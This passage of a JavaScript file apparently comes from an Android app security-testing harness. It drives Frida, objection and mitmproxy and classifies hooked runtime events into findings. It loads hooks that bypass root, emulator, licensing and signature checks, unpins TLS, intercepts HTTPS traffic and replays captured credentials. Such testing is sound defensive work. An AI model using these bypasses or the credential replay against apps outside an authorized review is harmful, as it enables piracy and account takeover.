  // React Native DSOs and dies on startup. Attach to the normally launched
  // process instead of treating the script as the problem.
  const spawnCrashPattern = /Process crashed|FATAL EXCEPTION|couldn't find DSO|libreactnative\.so/i;
  const acceptAttached = (attached) => Boolean(attached) && !fridaAttachFailed(attached.result);
  const attachFailurePattern = /Failed to attach|unable to access process with pid|no such process|no process found/i;
  const deviceLostPattern = /Waiting for USB device to appear|no devices\/emulators found|device '[^']*' not found|device offline/i;
  const stickyEnabled = process.env.ANDROID_FRIDA_STICKY !== "0";
  const sticky = stickyEnabled ? state.fridaSticky : null;
  const livePid = sticky && sticky.package === packageName ? await currentPackagePid(packageName) : "";
  // Some fixture surfaces are only exercised from Activity.onCreate. Reusing
  // the already-running process skips that code, so those modules must spawn
  // a fresh process with their hooks installed from the first instruction.
  const needsFreshSpawn = module.id === "clipboard";
  const canReuse = !needsFreshSpawn && Boolean(livePid) && sticky && sticky.pid === livePid;
  let attachedTo = null;
  let attempt = canReuse ? await executeAttached(30, livePid) : null;
  if (!attempt && !needsFreshSpawn && stickyEnabled && state.fridaBypassLoaded && module.id !== "bypass") {
    // A Frida spawn of an ARM-only app on an x86_64 emulator can stall at
    // "waiting for app to launch". Launch normally through the native bridge
    // and attach with the startup hooks instead.
    const attached = await runFridaAttached(packageName, moduleLauncher, scriptPaths, 30).catch(() => null);
    if (acceptAttached(attached)) {
      log("frida attached after normal launch", packageName, module.id, "pid", attached.argv?.[3] || "");
      attempt = { argv: attached.argv, result: attached.result };
      attachedTo = attached.processName;
    }
  }
  if (!attempt) attempt = await execute(30);
  let text = `${attempt.result.stdout}\n${attempt.result.stderr}`;
  if (canReuse) {
    const attachFailed = fridaAttachFailed(attempt.result);
    const appGone = !(await currentPackagePid(packageName));
    if (attachFailed || appGone) {
      log("sticky frida attach failed; respawning", packageName, module.id);
      attempt = await execute(30);
      text = `${attempt.result.stdout}\n${attempt.result.stderr}`;
    }
  }
  const firstDeviceLost = deviceLostPattern.test(text);
  if (!firstDeviceLost && (spawnFailurePattern.test(text) || spawnCrashPattern.test(text))) {
    const attached = await runFridaAttached(packageName, moduleLauncher, scriptPaths, 30).catch(() => null);
    if (acceptAttached(attached)) {
      attempt = { argv: attached.argv, result: attached.result };
      text = `${attached.result.stdout}\n${attached.result.stderr}`;
      attachedTo = attached.processName;
    }
  }
  if (!firstDeviceLost && !attachedTo && attempt.result.code !== 0 && loadFailurePattern.test(text)) {
    state.fridaReady = false;
    await ensureFrida().catch(() => false);
    await sleep(2000);
    attempt = await execute(30);
    text = `${attempt.result.stdout}\n${attempt.result.stderr}`;
    if (spawnFailurePattern.test(text) || spawnCrashPattern.test(text)) {
      const attached = await runFridaAttached(packageName, moduleLauncher, scriptPaths, 30).catch(() => null);
      if (acceptAttached(attached)) {
        attempt = { argv: attached.argv, result: attached.result };
        text = `${attached.result.stdout}\n${attached.result.stderr}`;
        attachedTo = attached.processName;
      }
    }
  }
  // Adaptive hooks: if the run shows a license rejection, a TLS/pinning
  // failure, or a root/emulator/debugger rejection, add only the script that
  // addresses it and retry once. The added scripts become part of the startup
  // set for later modules. Disable with ANDROID_FRIDA_ADAPTIVE=0.
  if (process.env.ANDROID_FRIDA_ADAPTIVE !== "0") {
    const adaptiveText = `${text}\n${await readCrashBuffer()}\n${await readRecentLogcat(packageName)}`;
    const missing = missingHookScripts(adaptiveText)
      .map((name) => ({ name, file: path.join(FRIDA_DIR, name) }))
      .filter(({ name, file }) => fs.existsSync(file) && !scriptPaths.some((item) => path.basename(item) === name));
    const failureSignal = attempt.result.code !== 0
      || /Exception|FATAL|Process crashed|failed|not licensed|error/i.test(text)
      || /LicenseClient|LicenseCheckException|SSLHandshake|Trust anchor|CertPathValidator/i.test(adaptiveText);
    if (missing.length && failureSignal) {
      if (!(state.fridaStartupScripts instanceof Set)) state.fridaStartupScripts = new Set();
      for (const { name } of missing) state.fridaStartupScripts.add(name);
      scriptPaths.unshift(...missing.map((item) => item.file));
      state.fridaSticky = null;
      log("adaptive hooks:", module.id, "retrying with", missing.map((item) => item.name).join(", "));
      attempt = await execute(30);
      text = `${attempt.result.stdout}\n${attempt.result.stderr}`;
    }
  }
  const fridaSessionStarted = !fridaAttachFailed(attempt.result)
    && !/Failed to spawn|unexpectedly timed out while waiting for app to launch|spawn already in progress|Waiting for USB device to appear|no devices\/emulators found|device '[^']*' not found|device offline|Emulator exited|Failed to load script|connection is closed/i.test(text);
  if (stickyEnabled) {
    const pidAfter = await currentPackagePid(packageName);
    // After a failed attach the runner respawns the app; record the new PIDs
    // so the next module can reuse it instead of launching yet another one.
    state.fridaSticky = fridaSessionStarted && pidAfter ? { package: packageName, pid: pidAfter } : null;
    if (state.fridaSticky) log("sticky frida session", packageName, "pid", state.fridaSticky.pid);
    else if (pidAfter) log("sticky frida session unavailable", packageName, "instrumentation did not attach");
    else log("sticky frida session unavailable", packageName, "process is no longer running");
  } else {
    state.fridaSticky = null;
  }
  // The bypass hooks only live as long as the Frida session. Later modules
  // may have to start a fresh process, so keep the bypass in the startup set
  // or the app exits on its root/emulator/license checks before the module runs.
  if (module.id === "bypass") {
    state.fridaBypassLoaded = state.fridaBypassLoaded || fridaSessionStarted;
    if (!(state.fridaStartupScripts instanceof Set)) state.fridaStartupScripts = new Set();
    if (fs.existsSync(path.join(FRIDA_DIR, "bypass.js"))) state.fridaStartupScripts.add("bypass.js");
    if (state.pairipDetected) state.fridaStartupScripts.add("pairipfix.js");
  }
  if (!(state.fridaStartupScripts instanceof Set)) state.fridaStartupScripts = new Set();
  const hookFailurePattern = /LicenseClient|LicenseCheckException|SSLHandshake|Trust anchor|CertPathValidator|root(?:ed)? device detected|tamper detected|integrity check failed|Failed to load script|Process crashed|FATAL EXCEPTION/i;
  let hookSuccess = attempt.result.code === 0
    && !fridaAttachFailed(attempt.result)
    && !loadFailurePattern.test(text)
    && !hookFailurePattern.test(text);
  if (!hookSuccess && memoryScripts.length && hookFailurePattern.test(text)) {
    const dropped = new Set(memoryScripts);
    for (const script of dropped) {
      state.fridaStartupScripts.delete(script);
      forgetHook(packageName, script);
    }
    for (let index = scriptPaths.length - 1; index >= 0; index -= 1) {
      if (dropped.has(path.basename(scriptPaths[index]))) scriptPaths.splice(index, 1);
    }
    state.fridaSticky = null;
    log("hook memory: dropping", [...dropped].join(","), "after failure for", module.id);
    attempt = await execute(30);
    text = `${attempt.result.stdout}\n${attempt.result.stderr}`;
    hookSuccess = attempt.result.code === 0
      && !loadFailurePattern.test(text)
      && !hookFailurePattern.test(text);
  } else if (hookSuccess) {
    for (const script of new Set(scriptPaths.map((item) => path.basename(item)))) {
      if (REUSABLE_HOOKS.has(script) && !rememberedHooks.includes(script)) {
        rememberHook(packageName, script, module.id);
      }
    }
  }
  const { argv, result } = attempt;
  for (const generatedScript of generatedScripts) fs.rmSync(generatedScript, { force: true });
  // A frida module can be the first thing that runs ARM64 native code (the
  // license bypass lets the app reach its ad/dynamic-code paths). If the crash
  // buffer shows the x86_64 linker rejecting ARM64 DSOs, this image cannot
  // execute the app; skip the rest of the dynamic phase instead of reporting
  // every module as an inconclusive crash.
  const runtimeEvidenceText = `${text}\n${await readCrashBuffer()}\n${await readRecentLogcat(packageName)}`;
  const installedExtract = await installedExtractNativeLibs(packageName).catch(() => null);
  const dsoFailure = state.armOnlyApp
    && installedExtract !== true
    && /couldn't find DSO to load|SoLoaderDSONotFoundError/i.test(runtimeEvidenceText);
  if (dsoFailure || crashTextShowsArm64Translation(runtimeEvidenceText)) {
    state.arm64TranslationBroken = dsoFailure
      ? "Package is ARM64-only. extractNativeLibs=true was applied, but this x86_64 guest cannot execute ARM64 native code (SoLoader could not find libreactnative.so). Use an arm64-v8a emulator with full CPU emulation or an external ARM64 device; dynamic results on this image are not representative."
      : "ARM64 native code cannot execute on this x86_64 emulator: the app process runs with guest architecture arm64, but the x86_64 linker/translator rejects ARM64 libraries (EM_AARCH64 vs EM_X86_64) and the process dies in a JNI trampoline. Dynamic instrumentation on this image is not representative; use a real ARM64 device.";
    log("arm64 execution failure detected during frida module:", module.id);
    return {
      id: module.id,
      label: module.label,
      kind: "frida",
      status: "skipped",
      reason: state.arm64TranslationBroken,
      observations: [],
      commands: [{
        id: module.id,
        argv,
        exit_code: result.code,
        stdout: truncate(result.stdout, 4000),
        stderr: truncate(result.stderr, 2000),
      }],
    };
  }
  const observations = [];
  for (const line of text.split(/\r?\n/)) {
    const parsed = parseFridaLine(line);
    if (!parsed) continue;
    if (parsed.type === "send" && parsed.payload?.type) observations.push(normalizeObservation(parsed.payload));
    else if (parsed.type) observations.push(parsed);
  }
  const risky = observations.filter((item) => {
    if (module.id === "webview") {
      return item.type === "webview.addJavascriptInterface"
        || item.type === "webview.onReceivedSslError"
        || (item.type === "webview.setWebContentsDebuggingEnabled" && item.enabled === true)
        || (item.type === "webview.setting" && item.value === true && /allowFile|allowContent|allowUniversal|javascriptEnabled|savePassword|mixedContent/i.test(String(item.setting || "")))
        || (item.type === "webview.loadUrl" && item.dangerousScheme === true);
    }
    if (module.id === "logging") {
      return item.sensitive === true;
    }
    if (module.id === "pending_intents") {
      const flags = Number(item.flags) || 0;
      return item.type === "pendingIntent.create" && item.mutable === true && (flags & 0x20000000) === 0;
    }
    if (module.id === "library_load") {
      return item.type === "library.load" && item.suspicious === true;
    }
    if (module.id === "java_hooks") {
      return item.type === "java.method" || item.type === "java.sharedPreferences";
    }
    if (module.id === "method_tamper") {
      const type = String(item.type || "");
      if (!type.startsWith("tamper.") || type === "tamper.ready") return false;
      const className = String(item.className || "");
      if (/^(sun|java|android|androidx|kotlin|kotlinx|com\.google|okhttp|retrofit|org\.apache|com\.facebook|com\.unity3d)\./i.test(className)) return false;
      return /auth|login|session|account|user|pin|password|biometric|license|onboard|tamper|root|emulator|integrity/i.test(`${className} ${item.method || ""} ${item.key || ""}`);
    }
    if (module.id === "native_hooks") {
      return item.type === "native.registerNatives"
        || item.type === "native.ssl.verifyMode"
        || (item.type === "native.dlopen" && /sdcard|data\/local\/tmp|cache|tmp/i.test(String(item.path || "")));
    }
    if (module.id === "auth_token") {
      // Only values that can actually authenticate a request count. Analytics
      // session ids, advertising ids, push tokens, and ad URLs are identifiers.
      return item.type === "auth.token" && item.sensitive === true && item.credential === true;
    }
    if (module.id === "api_calls" || module.id === "idor") {
      return item.type === "api.idor_candidate" || (item.type === "api.request" && item.scheme === "http");
    }
    if (module.id === "ssl_pinning") {
      return String(item.type || "").startsWith("tls.") || String(item.type || "").startsWith("ssl.") || String(item.type || "").startsWith("native.");
    }
    if (module.id === "crypto") {
      return (item.type === "crypto.Cipher.getInstance" && /ECB|DES/i.test(String(item.transformation || "")))
        || (item.type === "crypto.MessageDigest.getInstance" && /MD5|SHA-?1/i.test(String(item.algorithm || "")));
    }
    if (module.id === "native") {
      return item.type === "native.Runtime.exec" || item.type === "native.ProcessBuilder" || item.type === "native.DexClassLoader";
    }
    if (module.id === "storage") {
      return item.sensitive === true;
    }
    if (module.id === "bypass") {
      const type = String(item.type || "");
      // Build-field and Frida hiding run whether or not the app checks anything.
      // TLS unpinning is a harness hook. Neither is an application defect.
      if (type === "bypass.emulatorCheck" || type === "bypass.fridaCheck") return false;
      if (type.startsWith("tls.") || type.startsWith("ssl.")) return false;
      return type.startsWith("bypass.") && item.bypassed !== false;
    }
    if (module.id === "play_requirements") {
      return /^play\.(?:installer|signature|checkSignatures|integrity|licensing)$/.test(String(item.type || ""));
    }
    if (module.id === "runtime_probe") {
      return String(item.type || "").startsWith("runtime.");
    }
    if (module.id === "runtime_probe") {
      // The framework probe is inventory: it reports which runtimes and adapter
      // symbols exist. Its "runtime.ready" event is not a vulnerability.
      return false;
    }
    if (module.id === "clipboard") {
      return item.type === "clipboard.write" && item.sensitive === true;
    }
    if (module.id === "deserialization") {
      return item.type === "deserialization.read";
    }
    if (module.id === "intent_redirection") {
      return item.type === "intent.redirect";
    }
    if (module.id === "screenshot") {
      return (item.type === "screenshot.activity" || item.type === "screenshot.flag") && item.secure === false;
    }
    if (module.id === "tapjacking") {
      return item.type === "tapjacking.filter" && item.enabled === false;
    }
    if (module.id === "mono_hooks") {
      // mono.absent means the runtime is not loaded. Only an actual invoke
      // is a managed-hook observation.
      return item.type === "mono.invoke";
    }
    if (module.id === "telephony") {
      return String(item.type || "").startsWith("telephony.") && item.type !== "telephony.ready" && item.type !== "telephony.error";
    }
    return false;
  });
  const describeRiskyObservation = (item) => {
    const type = String(item.type || "event");
    if (type === "crypto.Cipher.getInstance") return `Cipher.getInstance(${item.transformation || "unknown"})`;
    if (type === "crypto.MessageDigest.getInstance") return `MessageDigest.getInstance(${item.algorithm || "unknown"})`;
    if (type === "webview.addJavascriptInterface") return `addJavascriptInterface(${item.name || item.interfaceName || "unknown"})`;
    if (type === "webview.setWebContentsDebuggingEnabled") return `setWebContentsDebuggingEnabled(${item.enabled === true})`;
    if (type === "webview.setting") return `WebSettings.${item.setting}=${item.value}`;
    if (type === "webview.loadUrl") return `loadUrl(${item.url || ""})${item.dangerousScheme ? " (dangerous scheme)" : ""}`;
    if (type === "webview.onReceivedSslError") return "onReceivedSslError handler invoked";
    if (type.startsWith("bypass")) return `${type}${item.reason ? ` (${item.reason})` : ""}`;
    if (type === "native.dlopen") return `dlopen(${item.path || "unknown"})`;
    if (type === "native.registerNatives") return `RegisterNatives(${item.class || item.name || "native"})`;
    if (type === "native.ssl.verifyMode") return `SSL verify mode ${item.mode ?? item.value ?? ""}`.trim();
    if (type === "java.method") return `${item.class || ""}.${item.method || ""}`.replace(/^\./, "") || type;
    if (type === "java.sharedPreferences") return `SharedPreferences(${item.name || item.key || ""})`;
    if (type === "java.string.equals") return `String.equals(${item.value || ""})`;
    if (type === "auth.token") return `auth token (${item.name || item.kind || "token"})`;
    if (type === "api.idor_candidate") return `IDOR candidate ${item.method || ""} ${item.url || ""}`.trim();
    if (type === "api.request") return `HTTP ${item.method || ""} ${item.url || ""}`.trim();
    if (type.startsWith("tls.") || type.startsWith("ssl.")) return `${type}${item.host ? ` (${item.host})` : ""}`;
    if (type === "library.load") return `loadLibrary(${item.name || item.path || ""})`;
    if (type === "play.installer") return `Play installer attribution (${item.api || "installer"})`;
    if (type === "play.signature") return `Play signature check (${item.source || (item.spoofed ? "spoofed" : "observed")})`;
    if (type === "play.checkSignatures") return "PackageManager.checkSignatures forced to match";
    if (type === "play.integrity") return `Play Integrity gate (${item.api || "integrity"})`;
    if (type === "play.licensing") return `Play licensing check (${item.api || "licensing"})`;
    return type;
  };
  const summarizeRisky = (items) => {
    const counts = new Map();
    for (const item of items) {
      const label = describeRiskyObservation(item);
      counts.set(label, (counts.get(label) || 0) + 1);
    }
    const top = [...counts.entries()]
      .sort((left, right) => right[1] - left[1])
      .slice(0, 6)
      .map(([label, count]) => (count > 1 ? `${label} ×${count}` : label));
    return `${items.length} risky runtime event${items.length === 1 ? "" : "s"} observed: ${top.join("; ")}.`;
  };
  const crashed = /FATAL EXCEPTION|Process crashed|UnsatisfiedLinkError|SIGSEGV|tombstone/i.test(text);
  const attachFailure = attachFailurePattern.test(text);
  const loadFailure = attachFailure || (result.code !== 0 && loadFailurePattern.test(text));
  const scriptFailure = /Failed to load script|connection is closed/i.test(text);
  const deviceLost = /Waiting for USB device to appear|no devices\/emulators found|device '[^']*' not found|device offline|Emulator exited/i.test(text);
  const spawnTimeout = /Failed to spawn|unexpectedly timed out while waiting for app to launch|spawn already in progress/i.test(text);
  const errorLines = (result.stderr || result.stdout || "").split(/\r?\n/).map((line) => line.trim()).filter(Boolean);
  const crashLine = errorLines.find((line) => /FATAL EXCEPTION|Process crashed|UnsatisfiedLinkError|SIGSEGV|ANR in|java\.lang\./i.test(line));
  const firstError = crashLine || errorLines[0] || `exit ${result.code}`;
  // An instrumentation failure is an environment result, not a security
  // result and not a reason to skip the module. Report it as inconclusive so
  // it stays visible instead of disappearing from the run.
  // A runtime probe is inventory, not a vulnerability verdict. It reports
  // which frameworks/adapters were detected so the UI can explain the limits
  // of the Java-layer hooks; it must never be a confirmed security finding.
  // Availability/ready lines prove the hook loaded, not that the app exercised
  // the target API. Without at least one non-availability runtime signal the
  // honest verdict is inconclusive, never "not reproduced".
  const runtimeSignals = observations.filter((item) => {
    const type = String(item.type || "");
    if (/(?:\.ready|\.available|\.error|\.settingsClass|\.settingsHooked|\.settingsDeclared|\.connectionClass|\.connectionError|initialized|loaded)$/i.test(type)) return false;
    if (type === "runtime.ready" || type === "mono.absent") return false;
    return true;
  });
  const monoAbsent = module.id === "mono_hooks"
    && observations.some((item) => item.type === "mono.absent")
    && !observations.some((item) => item.type === "mono.invoke");
  const inventoryProbe = module.id === "runtime_probe";
  const adapterFrameworks = inventoryProbe
    ? [...new Set(observations
      .filter((item) => /(?:runtime\.module|dart\.adapter\.available|react-native\.engine\.available|unity\.il2cpp\.available|react-native\.adapter\.available)/.test(String(item.type || "")) && item.available !== false && item.hooked !== 0)
      .map((item) => String(item.name || item.library || item.type || ""))
      .filter(Boolean))]
    : [];
  const status = monoAbsent
    ? "skipped"
    : inventoryProbe
    ? (scriptFailure || deviceLost || loadFailure || spawnTimeout || crashed ? "inconclusive" : "completed")
    : risky.length
      ? "confirmed"
      : scriptFailure || deviceLost || loadFailure || spawnTimeout || crashed
        ? "inconclusive"
        : runtimeSignals.length
          ? "not_reproduced"
          : "inconclusive";
  const reason = monoAbsent
    ? "The Mono/.NET runtime is not loaded in this process, so managed hooks do not apply."
    : inventoryProbe
    ? `Runtime framework probe completed: ${adapterFrameworks.length ? adapterFrameworks.join(", ") : "no Flutter, React Native, Unity, or Hermes runtime symbols detected"}. Adapter availability is reported separately; this is an inventory result, not a vulnerability.`
    : risky.length
    ? summarizeRisky(risky)
    : scriptFailure
      ? `Frida instrumentation failed to load: ${truncate(firstError, 300)}`
      : deviceLost
        ? `The emulator went offline during this module (SIGSEGV or lost adb transport), so the hooked APIs were not exercised. This is an environment result, not a security finding. ${truncate(firstError, 300)}`
        : spawnTimeout
          ? `The app did not start for instrumentation, so the hooked APIs were not exercised. This is an environment result, not a security finding; retry with a fresh device. ${truncate(firstError, 300)}`
          : attachFailure
            ? `Frida could not attach to the app process, so the hooked APIs were not exercised. This is an environment result, not a security finding. ${truncate(firstError, 300)}`
          : loadFailure
          ? `Frida instrumentation failed to load: ${truncate(firstError, 300)}`
          : crashed
            ? `The app crashed during instrumentation before the hooked APIs could be evaluated: ${truncate(firstError, 300)}`
            : runtimeSignals.length
              ? `${runtimeSignals.length} runtime event${runtimeSignals.length === 1 ? "" : "s"} observed; none matched the risky pattern.`
              : `Frida instrumentation loaded but the app did not invoke the ${module.label || module.id} APIs during the run.`;
  // Screenshot protection is only meaningful if the operator can see the
  // screen that was left unprotected. Capture the foreground activity while
  // the Frida session is still fresh and attach the image to the module.
  let screenshotPath = null;
  if (module.id === "screenshot" && risky.length) {
    screenshotPath = await captureScreenshot(state.suiteReviewId || reviewId || "").catch(() => null);
    if (screenshotPath) {
      observations.push({ type: "screenshot.capture", file: screenshotPath, activity: risky[0]?.activity || null });
    }
  }
  return {
    id: module.id,
    label: module.label,
    kind: "frida",
    status,
    reason,
    screenshot_path: screenshotPath,
    observations: observations.slice(0, 50),
    commands: [{
      id: module.id,
      argv,
      ...(attachedTo ? { attached_to: attachedTo } : {}),
      exit_code: result.code,
      stdout: truncate(result.stdout, 16000),
      stderr: truncate(result.stderr, 4000),
      timed_out: result.timedOut,
      duration_ms: result.duration_ms,
    }],
  };
}

function deriveIdorModule(module, results) {
  // IDOR is not a separate instrumentation pass. It is an analysis of the
  // requests already captured by api_calls, so derive it instead of spawning
  // the app again and reporting a launch failure as an IDOR result.
  const apiCalls = (results || []).find((item) => item.id === "api_calls");
  const base = {
    id: module.id,
    label: module.label,
    kind: module.kind || "frida",
    safety: module.safety || "read_only",
  };
  if (!apiCalls) {
    return {
      ...base,
      status: "inconclusive",
      reason: "IDOR could not be derived because API call interception did not run in this suite.",
      observations: [],
    };
  }
  const candidates = (apiCalls.observations || []).filter((item) => item.type === "api.idor_candidate");
  if (candidates.length) {
    return {
      ...base,
      status: "inconclusive",
      reason: `${candidates.length} IDOR candidate${candidates.length === 1 ? "" : "s"} derived from API call interception. Manual replay is required to confirm object-level authorization.`,
      observations: candidates,
    };
  }
  if (["not_reproduced", "confirmed"].includes(apiCalls.status)) {
    return {
      ...base,
      status: "not_reproduced",
      reason: "No ID-bearing API requests were observed in API call interception, so no IDOR candidates were generated.",
      observations: [],
    };
  }
  return {
    ...base,
    status: "inconclusive",
    reason: `Not evaluated: API call interception did not complete (${apiCalls.status || "unknown"}), so there were no captured requests to inspect for object identifiers.`,
    observations: [],
  };
}

const OBJECTION_NOISE = [
  /^\(agent\) Pre-v17 version of Frida detected/i,
  /^Warning: Input is not a terminal/i,
  /^Checking for a newer version of objection/i,
  /^Running a startup command/i,
  /^Exiting\.\.\.$/i,
  /^Asking jobs to stop/i,
  /^Unloading objection agent/i,
  /^\[tab\] for command suggestions/i,
  /^Runtime Mobile Exploration/i,
  /^by: @leonjza/i,
  /^_+\s+_+\s+_+\s+_+$/,
  /^\s*___\|/,
  /^\s*\|___\|/,
  /^\s*\| \. \|/,
];

function cleanObjectionOutput(value) {
  return String(value || "")
    .split(/\r?\n/)
    .map((line) => line.trim())
    .filter((line) => line && !OBJECTION_NOISE.some((pattern) => pattern.test(line)))
    .join("\n");
}

async function runObjectionModule(module, packageName, moduleLauncher) {
  const ready = await ensureFrida();
  if (!ready) {
    return {
      id: module.id,
      label: module.label,
      kind: "objection",
      safety: module.safety,
      status: "skipped",
      reason: state.fridaReason || "Frida server could not start on this device. Objection requires it.",
      observations: [],
    };
  }
  const commands = Array.isArray(module.commands) ? module.commands.map((item) => String(item)).filter(Boolean) : [];
  if (!commands.length) {
    return { id: module.id, label: module.label, kind: "objection", safety: module.safety, status: "skipped", reason: "No Objection commands were supplied.", observations: [] };
  }
  await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
  await waitForProcessGone(packageName);
  await sleep(800);
  await launchApp(packageName, moduleLauncher).catch(() => null);
  await sleep(3500);
  const results = [];
  const observations = [];
  const fridaFailure = /Frida server or gadget is not running|Unable to connect to frida|Failed to connect to frida|frida server.*not running/i;
  for (const command of commands) {
    // Objection's -c/--file-commands expects a filename, not an inline
    // command. Use the startup command (-s) and the non-deprecated -n name
    // selector, then the non-deprecated start subcommand.
    const argv = ["objection", "-n", packageName, "start", "-q", "-s", command];
    let result = await run(argv, { timeoutMs: 90000, maxOutput: 30000 });
    let raw = `${result.stdout}\n${result.stderr}`.replace(/\x1b\[[0-9;]*m/g, "");
    if (fridaFailure.test(raw)) {
      log("objection could not reach frida; restarting frida-server and retrying");
      await ensureFrida();
      result = await run(argv, { timeoutMs: 90000, maxOutput: 30000 });
      raw = `${result.stdout}\n${result.stderr}`.replace(/\x1b\[[0-9;]*m/g, "");
    }
    const cleaned = cleanObjectionOutput(raw);
    const output = cleaned.split(/\r?\n/).slice(0, 40).join("\n").slice(0, 3000);
    observations.push({ type: "objection.command", command, exit_code: result.code, output });
    results.push({
      id: command,
      argv,
      exit_code: result.code,
      stdout: truncate(cleaned, 10000),
      stderr: truncate(cleanObjectionOutput(result.stderr), 4000),
      timed_out: result.timedOut,
      duration_ms: result.duration_ms,
    });
    await sleep(600);
  }
  const failed = results.filter((item) => item.exit_code !== 0).length;
  const status = failed === 0 ? "confirmed" : failed === results.length ? "failed" : "inconclusive";
  return {
    id: module.id,
    label: module.label,
    kind: "objection",
    safety: module.safety,
    status,
    reason: `${results.length - failed}/${results.length} Objection command(s) completed.`,
    observations,
    commands: results,
  };
}

const NETWORK_SERVER_CACHE = new Map();

async function networkServerInfo(host) {
  const key = String(host || "").toLowerCase();
  if (!key) return { server_ip: null, server_geo: null };
  if (NETWORK_SERVER_CACHE.has(key)) return NETWORK_SERVER_CACHE.get(key);
  let info = { server_ip: null, server_geo: null };
  try {
    const resolved = await dnsLookup(key, { family: 4 });
    info.server_ip = resolved?.address || null;
  } catch { /* DNS may fail behind the proxy */ }
  if (info.server_ip && process.env.ANDROID_GEO_LOOKUP !== "0") {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 5000);
    try {
      const response = await fetch(`https://ipwho.is/${encodeURIComponent(info.server_ip)}`, {
        signal: controller.signal,
        headers: { Accept: "application/json" },
      });
      const data = await response.json().catch(() => null);
      if (data && data.success !== false) {
        info.server_geo = {
          continent: data.continent || null,
          country: data.country || null,
          country_code: data.country_code || null,
          region: data.region || null,
          city: data.city || null,
          latitude: data.latitude ?? null,
          longitude: data.longitude ?? null,
          timezone: data.timezone?.id || null,
          isp: data.connection?.isp || null,
          org: data.connection?.org || null,
          asn: data.connection?.asn || null,
        };
      }
    } catch { /* geolocation is best-effort */ } finally {
      clearTimeout(timer);
    }
  }
  NETWORK_SERVER_CACHE.set(key, info);
  return info;
}

async function enrichNetworkObservations(observations) {
  const hosts = [...new Set(observations.map((item) => item.host).filter(Boolean))].slice(0, 20);
  const info = new Map(await Promise.all(hosts.map(async (host) => [host, await networkServerInfo(host)])));
  return observations.map((observation) => ({
    ...observation,
    ...(info.get(observation.host) || { server_ip: null, server_geo: null }),
  }));
}

async function runNetworkModule(module, packageName, moduleLauncher) {
  const fridaReady = await ensureFrida().catch(() => false);
  await startMitm();
  const caInstalled = await installMitmCa();
  await setProxy(MITM_PORT);
  const unpin = path.join(FRIDA_DIR, "ssl-unpinning.js");
  const commands = [{
    id: "network-proxy",
    argv: ["mitmdump", "--listen-port", String(MITM_PORT)],
    exit_code: 0,
    stdout: "mitmproxy started",
    stderr: caInstalled ? "" : "CA not installed in the system store",
    timed_out: false,
    duration_ms: 0,
  }];
  const unpinObservations = [];
  if (fridaReady && fs.existsSync(unpin)) {
    const startupFiles = (state.fridaStartupScripts instanceof Set
      ? [...state.fridaStartupScripts]
      : (state.pairipDetected ? ["pairipfix.js"] : []))
      .map((name) => path.isAbsolute(String(name)) ? String(name) : path.join(FRIDA_DIR, name))
      .filter((file) => fs.existsSync(file) && file !== unpin);
    const scriptList = [...startupFiles, unpin];
    let interaction = null;
    let argv = ["frida", "-U", "-f", packageName, ...scriptList, "-q", "-t", "20"];
    let fridaResult = null;
    // Relaunch under the proxy so the app's startup requests are captured.
    // Attaching to an already-running process misses that traffic.
    const attached = await runFridaAttached(packageName, moduleLauncher, scriptList, 20).catch(() => null);
    if (attached && !fridaAttachFailed(attached.result) && !/unexpectedly timed out while waiting for app to launch/i.test(`${attached.result.stdout}\n${attached.result.stderr}`)) {
      argv = attached.argv;
      fridaResult = attached.result;
    } else {
      await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => {});
      await sleep(900);
      const fridaPromise = run(argv, { timeoutMs: 30000, maxOutput: 30000 });
      await sleep(2000);
      if (module.launcher_activity) {
        await launchApp(packageName, module.launcher_activity).catch(() => null);
        await sleep(1200);
      }
      interaction = interact(packageName, { events: 200, timeoutMs: 45000 });
      fridaResult = await fridaPromise;
      try { interaction.child.kill("SIGKILL"); } catch { /* ignore */ }
      await interaction.promise.catch(() => null);
    }
    const pidAfter = await currentPackagePid(packageName);
    state.fridaSticky = pidAfter && !fridaAttachFailed(fridaResult) ? { package: packageName, pid: pidAfter } : null;
    if (interaction) {
      try { interaction.child.kill("SIGKILL"); } catch { /* ignore */ }
      await interaction.promise.catch(() => null);
    }
    for (const line of `${fridaResult.stdout}\n${fridaResult.stderr}`.split(/\r?\n/)) {
      const parsed = parseFridaLine(line);
      if (!parsed) continue;
      if (parsed.type === "send" && parsed.payload?.type) unpinObservations.push(normalizeObservation(parsed.payload));
      else if (parsed.type) unpinObservations.push(parsed);
    }
    commands.push({
      id: "network-unpin",
      // Setup only: unpinning is how the capture reached HTTPS. It is not
      // evidence for a token/cleartext finding; the ssl_pinning module owns
      // that proof. Keep it out of the network module's evidence list.
      internal: true,
      phase: "setup",
      argv,
      exit_code: fridaResult.code,
      stdout: truncate(fridaResult.stdout, 8000),
      stderr: truncate(fridaResult.stderr, 4000),
      timed_out: fridaResult.timedOut,
      duration_ms: fridaResult.duration_ms,
    });
  } else {
    await launchApp(packageName, moduleLauncher).catch(() => null);
    const interaction = interact(packageName, { events: 200, timeoutMs: 25000 });
    await interaction.promise.catch(() => null);
  }
  await sleep(1500);
  await stopMitm();
  const rawRecords = readMitmCapture({ includeNoise: true });
  const records = rawRecords.filter((record) => !isMitmNoiseRecord(record));
  const systemNoiseCount = rawRecords.length - records.length;
  const replayImpacts = await replayCapturedCredentials(records);
  const hosts = [...new Set(records.map((record) => safeHost(record.url)).filter(Boolean))];
  const cleartext = records.filter((record) => String(record.url || "").startsWith("http://"));
  const auth = records.filter((record) => Object.keys(record.request_headers || {}).some((header) => /authorization|cookie|x-api-key/i.test(header)));
  const httpsAuth = auth.filter((record) => !String(record.url || "").startsWith("http://"));
  const tlsFailures = records.filter((record) => record.error);
  const sensitive = extractNetworkSecrets(records);
  const urlSecrets = sensitive.filter((item) => item.metadata?.location === "URL parameter");
  // HTTPS authorization headers are protected in transit and are not a
  // vulnerability by themselves. Only cleartext or URL-embedded secrets
  // confirm a network exposure.
  const status = cleartext.length || urlSecrets.length || replayImpacts.length ? "confirmed" : records.length ? "not_reproduced" : "inconclusive";
  const uniqueReplayStatements = [...new Set(replayImpacts.map((impact) => impact.statement))];
  if (records.length) {
    commands.push({
      id: "network-traffic",
      label: `Captured ${records.length} HTTP request${records.length === 1 ? "" : "s"}`,
      kind: "http",
      exit_code: 0,
      stdout: formatNetworkTrafficLog(records),
      stderr: "",
      timed_out: false,
      duration_ms: 0,
    });
  }
  const reason = records.length
